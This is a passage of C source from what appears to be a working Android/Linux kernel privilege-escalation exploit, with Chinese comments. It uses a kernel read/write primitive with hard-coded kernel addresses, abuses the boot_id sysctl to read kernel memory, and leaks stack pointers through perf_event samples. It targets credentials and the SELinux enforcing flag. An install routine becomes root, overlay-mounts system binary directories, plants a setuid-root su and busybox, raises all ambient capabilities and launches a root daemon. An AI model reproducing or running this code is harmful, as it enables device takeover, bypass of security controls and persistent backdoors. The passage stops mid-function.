  if (br_stamp(0, addr, n) != 0) { printf("kwrite: stamp fail addr=%#llx n=%zu\n", (unsigned long long)addr, n); fflush(stdout); return -1; }
  if (getenv("KS_WDBG")) { printf("kwrite: stamp ok addr=%#llx fd=%d\n", (unsigned long long)addr, g_br_fd); fflush(stdout); }
  if (vop) {
    { long long t0 = now_us(); while (!g_vop_done && now_us() - t0 < 500000) __asm__ __volatile__("yield"); }
    if (getenv("KS_WDBG")) { printf("kwrite: victimop done=%d ret=%d\n", g_vop_done, g_vop_ret); fflush(stdout); }
    if (!g_vop_done) g_vop_flag = 0;   /* v3.22: 超时清 flag，避免卡住后续 stamp */
    return g_vop_done ? (int)n : -1;
  }
  if (getenv("KS_DOUBLESTAMP")) { br_stamp(0, addr, n); }   /* v3.24: pwrite 前再 stamp 一次 */
  { ssize_t r = pwrite(g_br_fd, in, n, 0); if (r < 0) { printf("kwrite: pwrite fail r=%zd errno=%d fd=%d\n", r, errno, g_br_fd); fflush(stdout); } wtrace("path=kwrite-done addr=%#llx rc=%zd", (unsigned long long)addr, r); return (int)r; }
}

static void dump_logbuf_via_bridge(void)
{
  uint64_t _lp = 0; uint32_t _ll = 0;
  int _r1 = br_kread(0xffffff800a4e8138ULL + g_sel_slide, &_lp, 8);
  int _r2 = br_kread(0xffffff800a4e8140ULL + g_sel_slide, &_ll, 4);
  printf("FINM logbuf ptr=%#llx r=%d len=%#x r=%d\n", (unsigned long long)_lp, _r1, _ll, _r2); fflush(stdout);
  if (_r1 == 8 && _lp && _ll > 0 && _ll <= 0x400000) {
    uint64_t _doff = getenv("KS_DLOGOFF") ? strtoull(getenv("KS_DLOGOFF"), 0, 0) : 0;
    uint64_t _dlen = getenv("KS_DLOGLEN") ? strtoull(getenv("KS_DLOGLEN"), 0, 0) : 0x10000;
    uint64_t _n = _ll; if (_n > _dlen) _n = _dlen; if (_doff + _n > _ll) _n = _ll - _doff;
    uint64_t _cs = getenv("KS_DLOGCHUNK") ? strtoull(getenv("KS_DLOGCHUNK"), 0, 0) : 256;
    if (_cs > 4096) _cs = 4096; if (_cs < 64) _cs = 64;
    int _kwf = getenv("KS_DLOGKW") ? 1 : 0;
    int _cont = 0;
    unsigned char _buf[4096];
    for (uint64_t _off = _doff; _off + _cs <= _doff + _n; _off += _cs) {
      if (((_off - _doff) / _cs) % 64 == 0) { printf("FINM logscan off=%#llx\n", (unsigned long long)_off); fflush(stdout); }
      int _rr = br_kread(_lp + _off, _buf, _cs);
      if (_rr != (int)_cs) { printf("FINM logbuf rd fail off=%#llx r=%d\n", (unsigned long long)_off, _rr); fflush(stdout); break; }
      int _hit = 0;
      if (_kwf) { if (memmem(_buf, _cs, "Call trace", 10) || memmem(_buf, _cs, "Internal error", 14) || memmem(_buf, _cs, "CFI failure", 11) || memmem(_buf, _cs, "__cfi", 5) || memmem(_buf, _cs, "Oops", 4) || memmem(_buf, _cs, "Kernel panic", 12) || memmem(_buf, _cs, "BUG:", 4)) _hit = 1; }
      int _pr = _kwf ? (_hit || _cont > 0) : 1;
      if (_hit) _cont = 2;
      if (_pr && !_hit && _cont > 0) _cont--;
      if (_pr) {
        int _pc = 0; for (int _i = 0; _i < (int)_cs; _i++) { unsigned char _c = _buf[_i]; if (_c >= 32 && _c < 127) _pc++; }
        if (_pc >= 8) {
          printf("FINM LOG %#llx: ", (unsigned long long)_off);
          for (int _i = 0; _i < (int)_cs; _i++) { unsigned char _c = _buf[_i]; putchar((_c >= 32 && _c < 127) ? _c : '.'); }
          putchar('\n'); fflush(stdout);
        }
      }
    }
    printf("FINM logbuf dump done\n"); fflush(stdout);
  }
}

static void *trap_watch_fn(void *a) {
  (void)a;
  { char b[96]; int n = snprintf(b, sizeof b, "WORK watch enter tid=%d\n", (int)syscall(SYS_gettid)); if (n > 0) snap_emit(b, (size_t)n); }
  for (int i = 0; i < 1200; i++) {
    uint64_t v = 0;
    if (g_tr_init_ok) {
      int r = br_kread((uint64_t)g_uhid_slot + 0x10, &v, 8);
      if (r == 8 && v != g_tr_init) { printf("FINM TRAPFAIL2 addr=%#llx init=%#llx i=%d\n", (unsigned long long)v, (unsigned long long)g_tr_init, i); fflush(stdout); break; }
    }
    usleep(50000);
  }
  { char b[96]; int n = snprintf(b, sizeof b, "WORK watch exit tid=%d\n", (int)syscall(SYS_gettid)); if (n > 0) snap_emit(b, (size_t)n); }
  return NULL;
}
typedef struct { int cpu; int fd; off_t off; uint32_t wd; ssize_t res; } f2par_t;
static f2par_t g_f2par[8];
static void *f2par_fn(void *a) {
  f2par_t *p = (f2par_t *)a;
  if (getenv("KS_PARDBG")) { printf("FINM f2par go cpu=%d\n", p->cpu); fflush(stdout); }
  cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(p->cpu, &cs);
  int _ar = sched_setaffinity(0, sizeof(cs), &cs);
  if (getenv("KS_PARDBG")) { printf("FINM f2par aff cpu=%d r=%d\n", p->cpu, _ar); fflush(stdout); }
  p->res = pwrite(p->fd, &p->wd, 4, p->off);
  if (getenv("KS_PARDBG")) { printf("FINM f2par done cpu=%d res=%zd errno=%d\n", p->cpu, p->res, errno); fflush(stdout); }
  return NULL;
}
static int parse_bootid_hex(const char *s, unsigned char *b)
{
  int ni = 0, hi = 0;
  for (const char *q = s; q && *q && ni < 16; q++) {
    int d = -1;
    if (*q >= '0' && *q <= '9') d = *q - '0';
    else if (*q >= 'a' && *q <= 'f') d = *q - 'a' + 10;
    else if (*q >= 'A' && *q <= 'F') d = *q - 'A' + 10;
    if (d < 0) continue;
    if (!hi) b[ni] = (unsigned char)(d << 4);
    else { b[ni] |= (unsigned char)d; ni++; }
    hi ^= 1;
  }
  return ni;
}

static void bootid_trace_slot(const char *tag)
{
  uint64_t v = 0;
  int r = br_kread(g_bootid_data, &v, 8);
  printf("BOOTID-TRACE %s slot=%#llx value=%#llx r=%d orig=%#llx\n", tag,
         (unsigned long long)g_bootid_data, (unsigned long long)v, r,
         (unsigned long long)g_bootid_orig);
  fflush(stdout);
}

/* ★ 安全读：优先直接 br_kread；若 HARDENED_USERCOPY 或 bridge 不允许则回退到
 * boot_id ctl_table 的临时写-读-恢复路径。首次保存原指针后，纯读路径不再改写。 */
static int br_kread_bid(uint64_t addr, void *out, size_t n) {
  uint64_t t = addr;
  char s[128];
  unsigned char b[16]; int ni = 0, hi = 0; char *q;
  if (!g_bootid_orig_saved) {
    uint64_t ob = 0;
    if (br_kread(g_bootid_data, &ob, 8) != 8) {
      printf("bid: save-orig fail\n"); fflush(stdout); return -1;
    }
    g_bootid_orig = ob; g_bootid_orig_saved = 1;
    printf("bid: saved orig=%#llx data_slot=%#llx\n", (unsigned long long)ob, (unsigned long long)g_bootid_data); fflush(stdout);
    bootid_trace_slot("first");
  }
  g_bootid_slow_hits++;
  if (getenv("KS_BOOTID_WINDOW_US")) {
    unsigned long us = strtoul(getenv("KS_BOOTID_WINDOW_US"), 0, 0);
    if (us) usleep(us);
  }
  { int _kw = br_kwrite(g_bootid_data, &t, 8); if (_kw != 8) { printf("bid: kwrite fail %d\n", _kw); fflush(stdout); if (g_bootid_orig_saved) { uint64_t ob = g_bootid_orig; br_kwrite(g_bootid_data, &ob, 8); } return -1; } }
  memset(s, 0, sizeof s);
  { static int bidfd = -1;
    if (bidfd < 0) { bidfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY); }
    if (bidfd < 0) { if (g_bootid_orig_saved) { uint64_t ob = g_bootid_orig; br_kwrite(g_bootid_data, &ob, 8); } return -1; }
    { ssize_t rr = pread(bidfd, s, sizeof(s) - 1, 0); if (rr <= 0) { printf("bid: pread fail rr=%zd errno=%d\n", rr, errno); fflush(stdout); if (g_bootid_orig_saved) { uint64_t ob = g_bootid_orig; br_kwrite(g_bootid_data, &ob, 8); } return -1; } } }
  memset(b, 0, sizeof b);
  for (q = s; *q && ni < 16; q++) {
    int d = -1;
    if (*q >= '0' && *q <= '9') d = *q - '0';
    else if (*q >= 'a' && *q <= 'f') d = *q - 'a' + 10;
    else if (*q >= 'A' && *q <= 'F') d = *q - 'A' + 10;
    if (d < 0) continue;
    if (!hi) b[ni] = (unsigned char)(d << 4);
    else { b[ni] |= (unsigned char)d; ni++; }
    hi ^= 1;
  }
  if (ni < 16) { printf("bid: parse ni=%d\n", ni); fflush(stdout); if (g_bootid_orig_saved) { uint64_t ob = g_bootid_orig; br_kwrite(g_bootid_data, &ob, 8); } return -1; }
  memcpy(out, b, n > 16 ? 16 : n);
  if (g_bootid_orig_saved) {
    uint64_t ob = g_bootid_orig;
    br_kwrite(g_bootid_data, &ob, 8);
  }
  return (int)(n > 16 ? 16 : n);
}
/* ★ proc_do_uuid 在 table->data[8]==0 时会 get_random_bytes(data,16) 覆盖目标！
   所以读 8 字节必须从 addr-8 起读、让 gate 字节 = addr 的首字节（非 0 时安全），取高 8 字节。 */
static int br_bid8(uint64_t addr, uint64_t *out) {
  unsigned char t[16];
  if (br_kread_bid(addr - 8, t, 16) < 0) return -1;
  *out = *(uint64_t *)(t + 8);
  return 8;
}
/* 读 8 字节指针：从 addr-4 起 16 字节（gate = 目标第 4 字节，内核指针非 0），取中间 8 字节 */
static int rd_copy(const char *src, const char *dst, int mode) {
  { ssize_t z_ = write(1, "rdc: enter\n", 11); (void)z_; }
  { ssize_t z2a = write(1, "rdc: about-to-open-src\n", 24); (void)z2a; }
  int in = open(src, O_RDONLY);
  { char m_[64]; int ml_ = snprintf(m_, sizeof m_, "rdc: src fd=%d errno=%d\n", in, errno);
    ssize_t z2b = write(1, m_, (size_t)ml_); (void)z2b; }
  if (in < 0) return -1;
  { ssize_t z2c = write(1, "rdc: about-to-open-dst\n", 24); (void)z2c; }
  int out = open(dst, O_WRONLY|O_CREAT|O_TRUNC, mode);
  { char m_[64]; int ml_ = snprintf(m_, sizeof m_, "rdc: dst fd=%d errno=%d\n", out, errno);
    ssize_t z2d = write(1, m_, (size_t)ml_); (void)z2d; }
  if (out < 0) { close(in); return -2; }
  char buf[4096]; ssize_t r; long total = 0; int iter = 0;
  while ((r = read(in, buf, sizeof buf)) > 0) {
    ssize_t off = 0;
    while (off < r) { ssize_t w = write(out, buf + off, (size_t)(r - off)); if (w <= 0) break; off += w; }
    total += r; iter++;
    if (iter <= 2) { printf("rdc: read %zd total=%ld\n", r, total); fflush(stdout); }
  }
  close(in); close(out); chmod(dst, mode);
  printf("rdc: done total=%ld\n", total); fflush(stdout);
  return 0;
}
static void rd_install_root(void) {
  const char *dir = getenv("RD_DIR"); if (!dir) dir = "/data/local/tmp/root-debug";
  char s[256];
  printf("FINM install: enter uid=%d euid=%d\n", getuid(), geteuid()); fflush(stdout);
  { int r1 = setresgid(0,0,0); int r2 = setresuid(0,0,0);
    { char m_[96]; int ml_ = snprintf(m_, sizeof m_, "FINM install: setresuid r1=%d r2=%d errno=%d uid=%d\n", r1, r2, errno, getuid()); ssize_t z_ = write(1, m_, (size_t)ml_); (void)z_; } }
  { int sf = open("/proc/self/status", O_RDONLY);
    if (sf >= 0) { char b[8192]; ssize_t n = read(sf, b, sizeof b - 1); close(sf);
      if (n > 0) { b[n] = 0; char *q = strstr(b, "CapEff:"); if (q) { char *e = strchr(q, '\n'); if (e) *e = 0; printf("FINM install: %s\n", q); fflush(stdout); }
        q = strstr(b, "Uid:"); if (q) { char *e = strchr(q, '\n'); if (e) *e = 0; printf("FINM install: %s\n", q); fflush(stdout); }
        q = strstr(b, "Seccomp:"); if (q) { char *e = strchr(q, '\n'); if (e) *e = 0; printf("FINM install: %s\n", q); fflush(stdout); } } } }
  if (getenv("KS_READLOG")) {
    { DIR *dd = opendir("/data/vendor/aee_exp"); char nm_[128];
      if (dd) { struct dirent *de; int lim = 0; while ((de = readdir(dd)) && lim < 40) { int ml_ = snprintf(nm_, sizeof nm_, "FINM ls mtklog: %s\n", de->d_name); ssize_t z_ = write(1, nm_, (size_t)ml_); (void)z_; lim++; } closedir(dd); }
      else { int ml_ = snprintf(nm_, sizeof nm_, "FINM ls mtklog: opendir fail errno=%d\n", errno); ssize_t z_ = write(1, nm_, (size_t)ml_); (void)z_; } }
    { DIR *dd = opendir("/data/vendor/log/mtklog"); char nm_[128];
      if (dd) { struct dirent *de; int lim = 0; while ((de = readdir(dd)) && lim < 40) { int ml_ = snprintf(nm_, sizeof nm_, "FINM ls aee_exp: %s\n", de->d_name); ssize_t z_ = write(1, nm_, (size_t)ml_); (void)z_; lim++; } closedir(dd); }
      else { int ml_ = snprintf(nm_, sizeof nm_, "FINM ls aee_exp: opendir fail errno=%d\n", errno); ssize_t z_ = write(1, nm_, (size_t)ml_); (void)z_; } }
    const char *srcs[] = {"/data/vendor/aee_exp/history.log",
                          "/data/vendor/aee_exp/db_history", NULL};
    for (int i = 0; srcs[i]; i++) {
      char dst[128]; snprintf(dst, sizeof dst, "/data/local/tmp/aee_%d.txt", i);
      int r = rd_copy(srcs[i], dst, 0644);
      char m_[128]; int ml_ = snprintf(m_, sizeof m_, "FINM readlog: %s -> %d (%s)\n", srcs[i], r, dst);
      ssize_t z_ = write(1, m_, (size_t)ml_); (void)z_;
    }
  }
  { int t1 = open("/system/bin/sh", O_RDONLY); { char m_[64]; int ml_ = snprintf(m_, sizeof m_, "FINM install: probe /system/bin/sh fd=%d errno=%d\n", t1, errno); ssize_t z_ = write(1, m_, (size_t)ml_); (void)z_; } if (t1 >= 0) close(t1); }
  { int t2 = open("/data/local/tmp/root-debug/x.sh", O_RDONLY); { char m_[64]; int ml_ = snprintf(m_, sizeof m_, "FINM install: probe x.sh fd=%d errno=%d\n", t2, errno); ssize_t z_ = write(1, m_, (size_t)ml_); (void)z_; } if (t2 >= 0) close(t2); }
  printf("FINM install: A dir=%s\n", dir); fflush(stdout);
  snprintf(s, sizeof s, "%s/busybox", dir);
  printf("FINM install: B s=%s\n", s); fflush(stdout);
  printf("FINM install: calling rd_copy\n"); fflush(stdout);
  int t1 = rd_copy(s, "/data/local/tmp/rdbusy", 0755);
  printf("FINM install: copy-to-data test=%d\n", t1); fflush(stdout);
  { int nfd = open("/proc/1/ns/mnt", O_RDONLY);
    if (nfd >= 0) { int rr = setns(nfd, 0x00020000 /*CLONE_NEWNS*/); close(nfd);
      { char m_[64]; int ml_ = snprintf(m_, sizeof m_, "FINM install: setns pid1-mnt -> %d errno=%d\n", rr, errno); ssize_t z_ = write(1, m_, (size_t)ml_); (void)z_; } }
    else { printf("FINM install: open /proc/1/ns/mnt failed errno=%d\n", errno); fflush(stdout); } }
  printf("FINM install: mounting...\n"); fflush(stdout);
  const char *target = "/system/xbin";
  if (access("/system/xbin", F_OK) != 0) target = "/system/bin";
  if (getenv("KS_MNTTEST")) { const char *_md = getenv("KS_MNTDIR"); if (!_md || !*_md) _md = "/data/local/tmp/mnttest"; mkdir(_md, 0777); chmod(_md, 0777); target = _md; }
  mkdir("/data/local/tmp/rd-upper", 0777); mkdir("/data/local/tmp/rd-work", 0777);
  char opt[256]; snprintf(opt, sizeof opt, "lowerdir=%s,upperdir=/data/local/tmp/rd-upper,workdir=/data/local/tmp/rd-work", target);
  int m = mount("overlay", target, "overlay", 0, opt);
  printf("FINM install: overlay %s -> %d errno=%d\n", target, m, errno); fflush(stdout);
  if (m != 0) { m = mount("tmpfs", target, "tmpfs", 0, "mode=0755");
    printf("FINM install: tmpfs %s -> %d errno=%d (uid=%d euid=%d)\n", target, m, errno, getuid(), geteuid()); fflush(stdout); }
  char bp[128], sp[128];
  snprintf(bp, sizeof bp, "%s/busybox", target);
  snprintf(sp, sizeof sp, "%s/su", target);
  snprintf(s, sizeof s, "%s/busybox", dir); int r1 = rd_copy(s, bp, 0755);
  snprintf(s, sizeof s, "%s/su", dir);      int r2 = rd_copy(s, sp, 04755);
  chown(sp, 0, 0);
  chmod(sp, 04755);
  int acc = access(sp, X_OK);
  printf("FINM install: busybox=%d su=%d (su=%s access=%d)\n", r1, r2, sp, acc); fflush(stdout);
  { int rf = open("/data/local/tmp/rd_result.txt", O_WRONLY|O_CREAT|O_TRUNC, 0644);
    if (rf >= 0) { dprintf(rf, "mount=%d busybox=%d su=%d access=%d\n", m, r1, r2, acc); close(rf); } }
  if (getenv("KS_OVLTEST")) {
    const char *ods[] = {"/product/bin","/system_ext/bin","/system/bin","/vendor/bin",NULL};
    for (int i = 0; ods[i]; i++) {
      char oopt[256];
      mkdir("/data/local/tmp/rd-upper/ou", 0777); mkdir("/data/local/tmp/rd-upper/ow", 0777);
      snprintf(oopt, sizeof oopt, "lowerdir=%s,upperdir=/data/local/tmp/rd-upper/ou,workdir=/data/local/tmp/rd-upper/ow", ods[i]);
      int om = mount("overlay", ods[i], "overlay", 0, oopt);
      int oe = errno;
      printf("FINM ovltest: %s -> %d errno=%d\n", ods[i], om, oe); fflush(stdout);
      if (om == 0) umount(ods[i]);
    }
  }
  if (getenv("KS_PROD")) {
    char popt[256], psu[128], pbb[128], s2[160], pdir[160], po[200], pw[200];
    { const char *_pd = getenv("KS_PRODDIR"); if (!_pd || !*_pd) { snprintf(pdir, sizeof pdir, "/data/local/tmp/prod-%d", (int)getpid()); _pd = pdir; }
      snprintf(po, sizeof po, "%s/ou", _pd); snprintf(pw, sizeof pw, "%s/ow", _pd);
      mkdir(_pd, 0777); chmod(_pd, 0777); mkdir(po, 0777); mkdir(pw, 0777);
      printf("FINM prod: dir=%s\n", _pd); fflush(stdout);
      snprintf(popt, sizeof popt, "lowerdir=/product/bin,upperdir=%s,workdir=%s", po, pw); }
    int pm = mount("overlay", "/product/bin", "overlay", 0, popt);
    printf("FINM prod: mount /product/bin -> %d errno=%d\n", pm, errno); fflush(stdout);
    if (pm == 0) {
      snprintf(s2, sizeof s2, "%s/su", dir); int pr1 = rd_copy(s2, "/product/bin/su", 04755);
      snprintf(s2, sizeof s2, "%s/busybox", dir); int pr2 = rd_copy(s2, "/product/bin/busybox", 0755);
      chown("/product/bin/su", 0, 0); chmod("/product/bin/su", 04755);
      printf("FINM prod: su=%d busybox=%d su_access=%d\n", pr1, pr2, access("/product/bin/su", X_OK)); fflush(stdout);
      (void)psu; (void)pbb;
    }
  }
  { char dsrc[160], ddst[160];
    snprintf(dsrc, sizeof dsrc, "%s/rd_daemon2.sh", dir);
    snprintf(ddst, sizeof ddst, "%s/rd_daemon.sh", target);
    int r3 = rd_copy(dsrc, ddst, 0755);
    printf("FINM install: daemon copy=%d (%s)\n", r3, ddst); fflush(stdout);
    if (getenv("KS_FORKCAP")) {
      /* ★ fork 不 exec 的 caps 对照 */
      pid_t fp = fork();
      if (fp == 0) {
        FILE *fs = fopen("/proc/self/status", "r"), *fo = fopen("/data/local/tmp/forkcap.txt", "w");
        if (fs && fo) { char ln[256];
          while (fgets(ln, sizeof ln, fs)) {
            if (!strncmp(ln, "Uid:", 4) || !strncmp(ln, "Cap", 3) || !strncmp(ln, "NoNewPrivs", 10) || !strncmp(ln, "Seccomp", 7)) fputs(ln, fo); } }
        if (fo) fclose(fo); if (fs) fclose(fs);
        _exit(0); } }
    if (getenv("KS_DAEMON")) {
      char bbp[160]; snprintf(bbp, sizeof bbp, "%s/busybox", target);
      pid_t dp = fork();
      if (dp == 0) { setsid(); prctl(28 /*PR_SET_SECUREBITS*/, 0, 0, 0, 0);
        /* ★★ ambient caps：exec 后保能力（NOROOT 锁死下唯一路） */
        { struct { uint32_t version; int pid; } ch;
          struct { uint32_t effective, permitted, inheritable; } cd[2]; int i;
          memset(&ch, 0, sizeof ch); memset(cd, 0, sizeof cd);
          ch.version = 0x20080522; /* _LINUX_CAPABILITY_VERSION_3 */
          for (i = 0; i < 64; i++) { cd[i/32].permitted |= (uint32_t)(1ULL<<(i%32)); cd[i/32].inheritable |= (uint32_t)(1ULL<<(i%32)); }
          if (syscall(SYS_capset, &ch, cd) == 0) {
            int raised = 0;
            for (i = 0; i < 64; i++) { if (prctl(47 /*PR_CAP_AMBIENT*/, 2 /*RAISE*/, i, 0, 0) == 0) raised++; }
            printf("FINM ambient: capset ok raised=%d\n", raised); fflush(stdout);
          } else { printf("FINM ambient: capset FAIL errno=%d\n", errno); fflush(stdout); }
        }
        setenv("RD", target, 1);
        execl(bbp, "busybox", "sh", ddst, NULL); _exit(1); }
      printf("FINM install: daemon spawn pid=%d\n", (int)dp); fflush(stdout);
    } }
}

static uint64_t pgwalk_pte(uint64_t va, uint64_t g1, uint64_t *pte_out) {
  uint64_t base = 0xffffff8009d89000ULL + g_sel_slide;
  uint64_t e0 = 0, e1 = 0, e2 = 0;
  br_kread(base + ((va >> 30) & 0x1FF) * 8, &e0, 8);
  if (getenv("KS_PGWDBG")) { printf("pgwdbg L0 va=%#llx e0=%#llx\n", (unsigned long long)va, (unsigned long long)e0); fflush(stdout); }
  if ((e0 & 3) != 3) return 0;
  uint64_t t1 = (e0 & 0x0000FFFFFFFFF000ULL) + 0xffffffc000000000ULL - g1;
  br_kread(t1 + ((va >> 21) & 0x1FF) * 8, &e1, 8);
  if (getenv("KS_PGWDBG")) { printf("pgwdbg L1 va=%#llx e1=%#llx\n", (unsigned long long)va, (unsigned long long)e1); fflush(stdout); }
  if ((e1 & 3) == 1) { *pte_out = e1; if (getenv("KS_PGWDBG")) { printf("pgwdbg block va=%#llx e1=%#llx\n", (unsigned long long)va, (unsigned long long)e1); fflush(stdout); } return t1 + ((va >> 21) & 0x1FF) * 8; }
  if ((e1 & 3) != 3) return 0;
  uint64_t t2 = (e1 & 0x0000FFFFFFFFF000ULL) + 0xffffffc000000000ULL - g1;
  uint64_t pa = t2 + ((va >> 12) & 0x1FF) * 8;
  br_kread(pa, &e2, 8);
  *pte_out = e2;
  if (getenv("KS_PGWDBG")) { printf("pgwdbg va=%#llx e0=%#llx e1=%#llx pa=%#llx e2=%#llx\n", (unsigned long long)va, (unsigned long long)e0, (unsigned long long)e1, (unsigned long long)pa, (unsigned long long)e2); fflush(stdout); }
  return pa;
}

static int br_bid_k(uint64_t addr, int k, uint64_t *out) {
  unsigned char t[16];
  if (br_kread_bid(addr + (uint64_t)k - 8, t, 16) < 0) return -1;
  *out = *(uint64_t *)(t + (8 - k));
  return 8;
}

static int br_bid_ptr(uint64_t addr, uint64_t *out) {
  unsigned char t[16];
  if (br_kread_bid(addr - 1, t, 16) < 0) return -1;   /* gate=addr+7=内核指针最高字节(0xff) */
  *out = *(uint64_t *)(t + 1);
  return 8;
}
static int br_bid_comm(uint64_t task, char *cm) {
  unsigned char t[16];
  memset(cm, 0, 16);
  if (br_kread_bid(task + 0x7D0, t, 16) < 0) return -1;
  memcpy(cm, t + 8, 8);
  return 8;
}
static void *elect_thread(void *arg) {
    (void)arg;
    { int t = (int)syscall(SYS_gettid);
      { char eb[16]; snprintf(eb, sizeof eb, "E%d", t);   /* ★ 入口即改名，便于识别 tail */
        syscall(SYS_prctl, 15, eb, 0, 0, 0); }
      int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
      if (fd >= 0) { dprintf(fd, "ELECT tid=%d pid=%d\n", t, (int)getpid()); close(fd); } }
    { int last = -1;
      for (;;) {
        int eu = (int)geteuid();
        if (eu != last) {   /* ★ 只在 euid 变化时改名（减少系统调用） */
          char nb[16]; snprintf(nb, sizeof nb, "U%d", eu);
          syscall(SYS_prctl, 15 /*PR_SET_NAME*/, nb, 0, 0, 0);
          last = eu;
          report_self("elect");
        }
        if (eu == 0) elect_action();
        usleep(500000);   /* 500ms（原来 200ms） */
      } }
    return NULL;
}

static uint64_t g_cred_target = 0;  /* KS_CRED: 要覆盖 cred 的 task+0x638 */   /* main 已用 mm 设定读目标，waiter 不要覆盖 */    /* init_task 运行时地址（静态+slide）*/   /* 想读的内核地址 */   /* uhid miscdevice.fops 槽（+slide）*/
static long g_K = 0;          /* raw SP → bits 的常数偏移（由 waiter 标定）*/
static pthread_mutex_t g_pm = PTHREAD_MUTEX_INITIALIZER;
static int g_scpipe[2] = {-1,-1};
static uint64_t g_misclist = 0;
static uint64_t g_child = 0;   /* .bss 地址：byte1=0 ⇒ enforcing=0；[+0x10]=0 ⇒ rb_next 不乱走 */   /* ★ selinux_state.enforcing 运行时地址 */
static uint32_t g_minor = 0;       /* 伪造的 minor 号 */
static int g_perf_fd = -1;
static void *g_perf_ring = MAP_FAILED;
static volatile struct perf_event_mmap_page *g_perf_mp;
static unsigned char *g_perf_base;
static uint64_t g_perf_mask;
static uint64_t g_perf_tail;

static uint64_t g_perf_period = 10000;   /* 采样周期（ns），cred-stamp 时调小 */

static int perf_setup(int tid) {
  struct perf_event_attr a;
  int pgsz;
  memset(&a, 0, sizeof a);
  a.size = sizeof a;
  a.type = PERF_TYPE_SOFTWARE;
  a.config = PERF_COUNT_SW_CPU_CLOCK;
  a.sample_period = g_perf_period ? g_perf_period : 10000;
  a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
  a.sample_regs_intr = (1ULL << 31) | (1ULL << 32);
  a.exclude_kernel = 0;
  a.watermark = 1;
  a.wakeup_watermark = 1;
  g_perf_fd = (int)syscall(__NR_perf_event_open, &a, (pid_t)tid, -1, -1, 0);
  if (g_perf_fd < 0) return -1;
  pgsz = (int)sysconf(_SC_PAGESIZE);
  g_perf_ring = mmap(NULL, (size_t)(1+HW_PAGES)*pgsz, PROT_READ|PROT_WRITE, MAP_SHARED, g_perf_fd, 0);
  if (g_perf_ring == MAP_FAILED) return -1;
  g_perf_mp = (volatile struct perf_event_mmap_page *)g_perf_ring;
  g_perf_base = (unsigned char *)g_perf_ring + pgsz;
  g_perf_mask = (uint64_t)(HW_PAGES*pgsz - 1);
  g_perf_tail = 0;
  return 0;
}

/* 从 ring 里找 waiter_tid 的内核样本，返回 stack_base；失败返回 0 */
static __attribute__((noinline)) void gl_spin_futex(void) {
  int fw = 0x1234;
  for (int k = 0; k < 30000; k++)
    syscall(SYS_futex, &fw, 0, 0x9999, NULL, NULL, 0);
}

static uint64_t perf_stack_base(int tid) {
  uint64_t head;
  int rounds;
  int pgsz = (int)sysconf(_SC_PAGESIZE);
  int self_pid = (int)getpid();
  int dbg_total = 0, dbg_kern = 0;
  (void)pgsz;
  uint32_t dbg_tids[8]; int dbg_cnt[8]; int dbg_nt = 0;
  int found = 0; uint64_t found_sp = 0;
  if (g_perf_fd < 0) return 0;
  for (rounds = 0; rounds < 4000; rounds++) {
    uint64_t off, first;
    unsigned char rec[64];
    struct { uint32_t type; uint16_t misc; uint16_t size; } h;
    uint64_t ip, tidw, abi, sp;
    if ((rounds & 15) != 0) { continue; }
    __sync_synchronize();
    head = g_perf_mp->data_head;
    __sync_synchronize();
    while (g_perf_tail != head) {
      off = g_perf_tail & g_perf_mask;
      first = (uint64_t)(HW_PAGES*pgsz) - off;
      if (first > sizeof(rec)) first = sizeof(rec);
      memcpy(rec, g_perf_base + off, first);
      if (first < sizeof(rec)) memcpy(rec + first, g_perf_base, sizeof(rec) - first);
      memcpy(&h, rec, sizeof h);
      if (h.size < 8 || h.size > sizeof(rec)) break;
      if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
        memcpy(&ip,  rec + 8, 8);
        memcpy(&tidw, rec + 16, 8);
        memcpy(&abi, rec + 24, 8);
        memcpy(&sp,  rec + 32, 8);
        /* tidw = (tid << 32) | pid —— 与参考一致 */
        if (abi == 2) {
          uint32_t lo = (uint32_t)(tidw & 0xFFFFFFFFu);
          int q;
          dbg_kern++;
          if (g_nips < 512 && sp >= 0xFFFFFF8000000000ULL) g_ips[g_nips++] = ip;
          for (q = 0; q < dbg_nt; q++) if (dbg_tids[q] == lo) { dbg_cnt[q]++; break; }
          if (q == dbg_nt && dbg_nt < 8) { dbg_tids[dbg_nt] = lo; dbg_cnt[dbg_nt] = 1; dbg_nt++; }
        }
        dbg_total++;
        if (abi == 2 && sp >= 0xFFFFFF8000000000ULL &&
            (uint32_t)(tidw & 0xFFFFFFFFu) == (uint32_t)self_pid &&
            (uint32_t)(tidw >> 32) == (uint32_t)tid) {
          if (!found_sp) found_sp = sp;              /* 第一个样本的 SP */
          if (g_nips < 512) g_ips[g_nips++] = ip;    /* ★ 收集所有 IP */
          found = 1;
        }
      }
      g_perf_tail += h.size;
      g_perf_mp->data_tail = g_perf_tail;
    }
  }
  { int q;
    printf("PERFDBG pid=%d want_tid=%d total=%d kern=%d n_tids=%d\n",
           self_pid, tid, dbg_total, dbg_kern, dbg_nt);
    for (q = 0; q < dbg_nt; q++)
      printf("PERFDBG   tid=%u count=%d\n", dbg_tids[q], dbg_cnt[q]);
    fflush(stdout);
  }
  return found ? (found_sp & ~0x3FFFULL) : 0;
}
/* ★ 按 IP 范围过滤样本，返回该帧的 SP（用于 greqs 窗口 W = SP+0x30 的验证） */
static uint64_t perf_sp_iprange(int tid, uint64_t lo, uint64_t hi) {
  uint64_t head, ret = 0, base = 0; int rounds;
  int pgsz = (int)sysconf(_SC_PAGESIZE);
  int self_pid = (int)getpid();
  uint64_t uv[24]; int uc[24]; int nu = 0; int total = 0;
  if (g_perf_fd < 0) return 0;
  for (rounds = 0; rounds < 4000; rounds++) {
    uint64_t off, first; unsigned char rec[64];
    struct { uint32_t type; uint16_t misc; uint16_t size; } h;
    uint64_t ip, tidw, abi, sp;
    if ((rounds & 15) != 0) continue;
    __sync_synchronize();
    head = g_perf_mp->data_head;
    __sync_synchronize();
    while (g_perf_tail != head) {
      off = g_perf_tail & g_perf_mask;
      first = (uint64_t)(HW_PAGES * pgsz) - off;
      if (first > sizeof(rec)) first = sizeof(rec);
      memcpy(rec, g_perf_base + off, first);
      if (first < sizeof(rec)) memcpy(rec + first, g_perf_base, sizeof(rec) - first);
      memcpy(&h, rec, sizeof h);
      if (h.size < 8 || h.size > sizeof(rec)) break;
      if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
